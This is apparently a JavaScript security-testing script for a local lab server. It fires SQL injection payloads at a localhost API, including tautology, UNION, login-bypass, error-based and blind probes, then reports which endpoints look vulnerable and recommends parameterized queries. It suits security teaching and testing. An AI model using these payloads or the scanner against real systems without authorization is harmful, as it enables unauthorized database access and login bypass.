const http = require('http');
const https = require('https');
const querystring = require('querystring');

class BasicSQLInjectionTester {
    constructor() {
        this.baseUrl = 'http://localhost:3000';
        this.testResults = [];
    }

    async makeRequest(method, path, data = null, headers = {}) {
        return new Promise((resolve, reject) => {
            const url = new URL(this.baseUrl + path);
            const options = {
                hostname: url.hostname,
                port: url.port || 80,
                path: url.pathname + url.search,
                method: method.toUpperCase(),
                headers: {
                    'Content-Type': 'application/json',
                    'User-Agent': 'Security-Tester/1.0',
                    ...headers
                }
            };

            if (data && method.toUpperCase() === 'POST') {
                const postData = typeof data === 'string' ? data : JSON.stringify(data);
                options.headers['Content-Length'] = Buffer.byteLength(postData);
            }

            const req = http.request(options, (res) => {
                let responseData = '';
                res.on('data', (chunk) => {
                    responseData += chunk;
                });
                res.on('end', () => {
                    try {
                        const jsonData = JSON.parse(responseData);
                        resolve({
                            statusCode: res.statusCode,
                            headers: res.headers,
                            data: jsonData
                        });
                    } catch (error) {
                        resolve({
                            statusCode: res.statusCode,
                            headers: res.headers,
                            data: responseData
                        });
                    }
                });
            });

            req.on('error', reject);

            if (data && method.toUpperCase() === 'POST') {
                const postData = typeof data === 'string' ? data : JSON.stringify(data);
                req.write(postData);
            }

            req.end();
        });
    }

    async testBasicSQLInjection() {
        console.log('🔍 Testing Basic SQL Injection Vulnerabilities\n');

        const tests = [
            {
                name: 'GET Parameter - Basic Injection',
                method: 'GET',
                path: '/api/user?id=1\' OR \'1\'=\'1',
                expected: 'SQL injection vulnerability'
            },
            {
                name: 'GET Parameter - Union Injection',
                method: 'GET',
                path: '/api/user?id=1 UNION SELECT 1,2,3,4--',
                expected: 'Union-based SQL injection'
            },
            {
                name: 'POST Parameter - Authentication Bypass',
                method: 'POST',
                path: '/api/login',
                data: { username: "admin' OR '1'='1' --", password: "anything" },
                expected: 'Authentication bypass'
            },
            {
                name: 'Search Parameter - Wildcard Injection',
                method: 'GET',
                path: '/api/search?q=test\' OR \'1\'=\'1',
                expected: 'Search injection'
            },
            {
                name: 'Product Parameter - Error-based Injection',
                method: 'GET',
                path: '/api/product?id=1\'',
                expected: 'SQL error exposure'
            },
            {
                name: 'Category Parameter - Blind Injection',
                method: 'GET',
                path: '/api/category?cat_id=1 AND (SELECT COUNT(*) FROM users)>0--',
                expected: 'Blind SQL injection'
            }
        ];

        for (const test of tests) {
            try {
                console.log(`📝 Testing: ${test.name}`);
                console.log(`   URL: ${test.method} ${test.path}`);
                
                const response = await this.makeRequest(test.method, test.path, test.data);
                
                const vulnerable = this.analyzeResponse(response, test);
                
                this.testResults.push({
                    name: test.name,
                    vulnerable: vulnerable,
                    status: response.statusCode,
                    response: response.data
                });

                if (vulnerable) {
                    console.log('   ✅ VULNERABLE - SQL injection detected!');
                    if (response.data.query) {
                        console.log(`   📋 Query: ${response.data.query}`);
                    }
                } else {
                    console.log('   ❌ Not vulnerable or protected');
                }
                
                console.log('');
                
                // Add delay between requests
                await new Promise(resolve => setTimeout(resolve, 500));
                
            } catch (error) {
                console.log(`   ❌ Error: ${error.message}\n`);
                this.testResults.push({
                    name: test.name,
                    vulnerable: false,
                    error: error.message
                });
            }
        }
    }

    analyzeResponse(response, test) {
        // Check for SQL injection indicators
        const indicators = [
            'sql',
            'syntax error',
            'sqlite_',
            'mysql_',
            'postgresql',
            'ORA-',
            'Microsoft SQL Server',
            'query',
            'database'
        ];

        const responseText = JSON.stringify(response.data).toLowerCase();
        
        // Check if response contains SQL-related errors or data
        const hasIndicators = indicators.some(indicator => 
            responseText.includes(indicator.toLowerCase())
        );

        // Check for successful authentication bypass
        if (test.name.includes('Authentication') && response.data.success) {
            return true;
        }

        // Check for SQL errors (status 500 with SQL content)
        if (response.statusCode === 500 && hasIndicators) {
            return true;
        }

        // Check if query is exposed
        if (response.data.query) {
            return true;
        }

        // Check for unusual amount of data (might indicate union injection success)
        if (response.data.users && response.data.users.length > 1) {
            return true;
        }

        return hasIndicators;
    }

    generateReport() {
        console.log('📊 SQL Injection Test Report\n');
        console.log('='.repeat(50));
        
        const vulnerableTests = this.testResults.filter(test => test.vulnerable);
        const totalTests = this.testResults.length;
        
        console.log(`Total Tests: ${totalTests}`);
        console.log(`Vulnerable Endpoints: ${vulnerableTests.length}`);
        console.log(`Success Rate: ${((vulnerableTests.length / totalTests) * 100).toFixed(1)}%\n`);
        
        this.testResults.forEach((result, index) => {
            console.log(`${index + 1}. ${result.name}`);
            console.log(`   Status: ${result.vulnerable ? '🚨 VULNERABLE' : '✅ Secure'}`);
            if (result.error) {
                console.log(`   Error: ${result.error}`);
            }
            console.log('');
        });

        console.log('⚠️  Recommendations:');
        console.log('   1. Use parameterized queries/prepared statements');
        console.log('   2. Implement proper input validation');
        console.log('   3. Use least privilege database accounts');
        console.log('   4. Implement proper error handling');
        console.log('   5. Regular security testing with tools like SQLmap');
        
        return this.testResults;
    }

    async checkServerStatus() {
        try {
            await this.makeRequest('GET', '/api/endpoints');
            return true;
        } catch (error) {
            return false;
        }
    }
}

async function main() {
    const tester = new BasicSQLInjectionTester();
    
    console.log('🔒 Basic SQL Injection Security Tester\n');
    
    // Check if server is running
    console.log('🌐 Checking server status...');
    const serverRunning = await tester.checkServerStatus();
    
    if (!serverRunning) {
        console.log('❌ Server is not running at http://localhost:3000');
        console.log('💡 Please start the server first:');
        console.log('   node server.js');
        console.log('   or run: start.bat');
        return;
    }
    
    console.log('✅ Server is running\n');
    
    // Run tests
    await tester.testBasicSQLInjection();
    
    // Generate report
    tester.generateReport();
    
    console.log('\n💡 For advanced testing with SQLmap:');
    console.log('   1. Install Python: https://www.python.org/downloads/');
    console.log('   2. Download SQLmap: https://github.com/sqlmapproject/sqlmap');
    console.log('   3. Run: python sqlmap.py -u "http://localhost:3000/api/user?id=1"');
}

if (require.main === module) {
    main().catch(console.error);
}

module.exports = BasicSQLInjectionTester;